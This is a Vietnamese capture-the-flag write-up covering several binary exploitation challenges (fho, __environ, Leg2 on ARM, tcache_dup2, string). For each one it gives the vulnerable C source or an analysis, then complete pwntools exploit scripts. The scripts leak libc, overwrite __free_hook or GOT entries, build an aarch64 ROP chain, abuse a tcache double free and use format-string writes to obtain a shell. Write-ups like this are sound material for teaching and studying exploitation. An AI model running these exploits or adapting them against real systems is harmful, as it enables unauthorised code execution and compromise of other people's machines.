        log.info("Found nothing")

# Stage 2: Overwrite function pointer
p.sendline(b'3')
p.sendlineafter(b'Index : ', str(rare_index).encode())

payload = p64(GET_SHELL)

p.sendlineafter(
    b"Please enter mineral's description : ",
    payload
)

log.success(f"Overwritten pointer with {hex(GET_SHELL)}")

# Stage 3: Trigger
p.sendlineafter(b'>> ', b'2')

p.interactive()

```
# fho
![image](https://hackmd.io/_uploads/rJv0UhdAzx.png)
Cho phép ghi giá trị tùy ý vào địa chỉ tùy ý.
Ý tưởng là ghi đè `__free_hook`  thành system, rồi nhập `/bin/sh` 
![image](https://hackmd.io/_uploads/BJTAL3_AGl.png)
Cần leak libc.
```python=

payload = b'A' * 0x48

sa(b"Buf: ", payload)

p.recvuntil(b"A" * 0x48)
leak_libc = u64(p.recv(6)+ b"\x00\x00")
libc.address = leak_libc - 0x21bf7
print(hex(libc.address))

system = libc.symbols['system']
binsh = next(libc.search(b"/bin/sh"))
free_hook = libc.symbols['__free_hook']

sla(b"To write: ",  str(free_hook).encode())
sla(b"With: ", str(system).encode())

sla(b"To free: ", str(binsh).encode())
p.interactive()
```
# __environ
![image](https://hackmd.io/_uploads/ry0rkx90zl.png)
Chương trình đọc file flag vào stack, in ra stdout giúp leak stack, vậy thì ta chỉ cần tính toán địa chỉ `__environ` => leak được stack, rồi tính offset tới địa chỉ flag
```python=

p.recvuntil(b"stdout: ", )
leak = int(p.recvline().strip(), 16)
libc.address  = leak - 0x21a780
environ = libc.address + 0x221200

sla(b"> ", b"1")
sla(b"Addr: " , str(environ).encode())

leak_stack = u64(p.recv(6)+ b"\x00\x00")
print(hex(leak_stack))


flag = leak_stack -   0x1568
sla(b"> ", b"1")
sla(b"Addr: " , str(flag).encode())
p.interactive()

```
# Leg2
1 bài arm
![image](https://hackmd.io/_uploads/r1ZW8LoAzg.png)
Có file kernel, rootfs(Initial RAM Filesystem / initrd)(à một tệp lưu trữ đóng gói (thường là cpio hoặc cpio.gz được Buildroot tạo ra) chứa toàn bộ cấu trúc thư mục gốc (/) của hệ điều hành Linux tối giản được nạp trực tiếp lên RAM).
![image](https://hackmd.io/_uploads/HJnEL8iCze.png)
![image](https://hackmd.io/_uploads/HybHILiCfe.png)
Bài có lỗi fmt , bof , do bài không có hàm `get_shell` nên ta cần rop để leak libc gọi `system("/bin/sh")`.
![image](https://hackmd.io/_uploads/HJJKLLjRMx.png)
PIE bật  nên cũng cần leak binary.
![image](https://hackmd.io/_uploads/rJZ7GDoAMl.png)
Tại đây ta dùng `%9$p`( calling covention của arm là từ X1 -> X7 rồi mới tới stack) để leak được binary

Tuy nhiên do binary này liên kết động với musl libc (ld-musl-aarch64.so.1), và hàm vfprintf của musl cấm nhảy cóc tham số vị trí (%n$).
![image](https://hackmd.io/_uploads/HkCV8v2AMl.png)
Nên ta phải nhập tuần tự `%p.%p.%p.%p.%p.%p.%p.%p.%p`.
Sau khi nhập như trên nó sẽ ra cả giá trị x1 đến sp+008
![image](https://hackmd.io/_uploads/Syyc_v30Ml.png)
![image](https://hackmd.io/_uploads/Sk4cuv3Rzg.png)
![image](https://hackmd.io/_uploads/HkKojdnCGl.png)
![image](https://hackmd.io/_uploads/By6u6dhCMx.png)
Tại X3 = 0x7c231c596f4c thuộc libc
X7 = 0x7c231e780c90 thuộc binary
![image](https://hackmd.io/_uploads/HyhZJKh0zl.png)
## ROP chain 

Sau khi leak xong, ta sẽ ROP-chain để gọi system("cat /flag ")
Do file chal không có, nên ta sẽ tìm trong file libc
`ROPgadget --binary rootfs_dir/lib/libc.so | grep -F 'ldr x0, [sp'`
![image](https://hackmd.io/_uploads/Hy2vcKnRzg.png)
Tìm system :  `readelf -Ws rootfs_dir/lib/libc.so | grep -w system`
![image](https://hackmd.io/_uploads/Skykeqh0Gl.png)
Tìm chuỗi : `strings -a -t x rootfs_dir/lib/libc.so | grep -F '/bin/sh'`
![image](https://hackmd.io/_uploads/Sy8wx53CGl.png)
Tại lệnh ret cuối 
![image](https://hackmd.io/_uploads/rJ6DH3hCGe.png)
![image](https://hackmd.io/_uploads/BJeOSn3Czg.png)
Ta tính được offset để bắt đầu ghi đè LR của vuln
Ta có  
![image](https://hackmd.io/_uploads/HyEOA3nAMx.png)

Khi vuln trả về main+16:
1. SP vẫn là buffer + 0x100.
2. ldp lấy saved x29 và x30 từ stack.
3. SP tăng thêm 0x10.
4. ret nhảy tới địa chỉ chúng ta ghi đè trong x30(buffer + 0x100).

Khi nhảy về hàm main, ldp lại đọc 16 byte tại sp đưa vào x29 và x30, sp lại tăng thêm 0x10 => 
Vì vậy, khi gadget đầu tiên được thực thi:
SP = buffer + 0x110.
Sau khi vào gadget :
- `ldr x0, [sp, #0x18]` → đọc tại `buffer + 0x110 + 0x18 = binsh`.
- `ldp x19, x30, [sp], #0x60` → đọc x19 = 0 (dòng 3) và x30 = system (dòng 4).
- ret → nhảy vào system("/bin/sh")
```python=

sla(b"your name > ", b"%p.%p.%p.%p.%p.%p.%p.%p.%p")

p.recvuntil(b"Hi! ")
raw_leak = p.recvline().strip()

log.info(f"Raw output: {raw_leak}")

# Parse leaks

leaks = [int(addr, 16) for addr in raw_leak.split(b'.')]

for i, addr in enumerate(leaks):
    print(f"Index [{i}] (%{i+1}$p): {hex(addr)}")

libc_leak = leaks[2]
libc_base = libc_leak - 0x46f4c

binary_leak = leaks[6]
binary = binary_leak - 0xc90

gadget = libc_base + 0x1f454

system = libc_base + 0x3e9b4
binsh = libc_base + 0x91087


# 1f454: ldr x0, [sp, #0x18]          ; Nạp 8 byte tại [sp + 0x18] vào x0
# 1f458: ldp x19, x30, [sp], #0x60    ; Nạp [sp] vào x19, [sp + 0x8] vào x30, sau đó sp += 0x60
# 1f45c: ret                          ; Nhảy tới địa chỉ vừa nạp vào x30




payload = b"A" * 0x100
payload += flat(
    0,          # Saved x29 của main
    gadget,     # Saved x30 của main    buffer + 0x110
    0,          # x19              
    system,     # x30 của gadget
    0,          # Padding
    binsh       # x0 = /bin/sh             buffer + 0x110 + 0x18
)

sla(b"> ", payload)


p.interactive()
```

###  cách debug
terminal 1 : chạy ` qemu-aarch64 -L ./rootfs_dir -g 1234 ./chal`
terminal 2 : gdb-multiarch ./chal
cấu hình
```
set architecture aarch64

set sysroot ./rootfs_dir

set solib-search-path ./rootfs_dir/lib:./rootfs_dir/usr/lib

set pagination off

set disassemble-next-line on

set breakpoint pending on
```
# tcache_dup2
```cpp=
#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>

char *ptr[7];

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
}

void create_heap(int idx) {
    size_t size;

    if (idx >= 7)
        exit(0);

    printf("Size: ");
    scanf("%ld", &size);

    ptr[idx] = malloc(size);

    if (!ptr[idx])
        exit(0);

    printf("Data: ");
    read(0, ptr[idx], size-1);
}

void modify_heap() {
    size_t size, idx;

    printf("idx: ");
    scanf("%ld", &idx);

    if (idx >= 7)
        exit(0);

    printf("Size: ");
    scanf("%ld", &size);

    if (size > 0x10)
        exit(0);

    printf("Data: ");
    read(0, ptr[idx], size);
}

void delete_heap() {
    size_t idx;

    printf("idx: ");
    scanf("%ld", &idx);
    if (idx >= 7)
        exit(0);

    if (!ptr[idx])
        exit(0);

    free(ptr[idx]);
}

void get_shell() {
    system("/bin/sh");
}
int main() {
    int idx;
    int i = 0;

    initialize();

    while (1) {
        printf("1. Create heap\n");
        printf("2. Modify heap\n");
        printf("3. Delete heap\n");
        printf("> ");

        scanf("%d", &idx);

        switch (idx) {
            case 1:
                create_heap(i);
                i++;
                break;
            case 2:
                modify_heap();
                break;
            case 3:
                delete_heap();
                break;
            default:
                break;
        }
    }
}

```
Dễ thấy có lỗi uaf ở đây
![image](https://hackmd.io/_uploads/HJMzqAFkQg.png)
Bài có sẵn bài `get_shell` , pie tắt nên có thể ghi đè exit_got thành `get_shell`
```python=
def create(size, data):
    sla(b"> ", b"1")
    sla(b"Size: ", str(size).encode())
    sla(b"Data: ", data)


def modi(idx, size, data):
    sla(b"> ", b"2")
    sla(b"idx: ", str(idx).encode())
    sla(b"Size: ", str(size).encode())
    sla(b"Data: ", data)

def delete(idx):
    sla(b"> ", b"3")
    sla(b"idx: ", str(idx).encode())


get_shell = 0x401530
exit_got = 0x404060

create(0x20, b"AAAA")
create(0x20, b"BBBB")
delete(1)
delete(0)
modi(0, 0x10, b"A" * 0x10)          # clear key 
delete(0)            # double free
create(0x20, p64(exit_got))

create(0x20, b"BBBB" )
create(0x20, p64(get_shell) )

sla(b"> ", b"2")
sla(b"idx: ", b"99999")

p.interactive()
```
# string
```cpp=
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <signal.h>
#include <string.h>

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    close(2);
    dup2(1, 2);

    signal(SIGALRM, alarm_handler);
    alarm(60);
}


void input(char *buf) {
	printf("Input: ");
	read(0, buf, 255);
}

void print(char *buf) {
	warnx(buf);
}

int main() {
	int idx;
	char buf[256];

	initialize();

	memset(buf, 0, sizeof(buf));

	while(1) {
		printf("1. Input\n");
		printf("2. Print\n");
		printf("3. Exit\n");
		printf("> ");

		scanf("%d", &idx);
		switch(idx) {
			case 1:
				input(buf);
				break;
			case 2:
				print(buf);
				break;
			default:
				break;
		}
	}
	return 0;
}

```
![image](https://hackmd.io/_uploads/r1Hf1biJXg.png)
Ta có lỗi fmt ở `warnx`
![image](https://hackmd.io/_uploads/HJXVw-sy7l.png)
với `%71$p` ta có thể leak được libc, do `x32` sẽ lưu tham số trên stack thay vì thanh ghi .
Payload:
```python=
sla(b"> ", b"1")
payload = b"%71$p"
sla(b"Input: ", payload)
sla(b"> ", b"2")

p.recvuntil(b"string: ")
leak = int(p.recvline(), 16)
print(hex(leak))

libc =   leak - 0x18637
system =  libc +  0x3a940
warn_got = 0x804a02c

payload = p32(warn_got)
payload += p32(warn_got + 2)

system1 = system & 0xffff
system2 = (system >> 16) % 0xffff
payload += f"%3${system1-8}c%5$hn".encode()
payload += f"%4${(system2- system1) & 0xffff}c%6$hn".encode()

sla(b"> ", b"1")
sa(b"Input: ", payload)
sla(b"> ", b"2")

# Stage 2: thay buffer bằng /bin/sh
sla(b"> ", b"1")
sa(b"Input: ", b"/bin/sh\x00")
sla(b"> ", b"2")

p.interactive()

```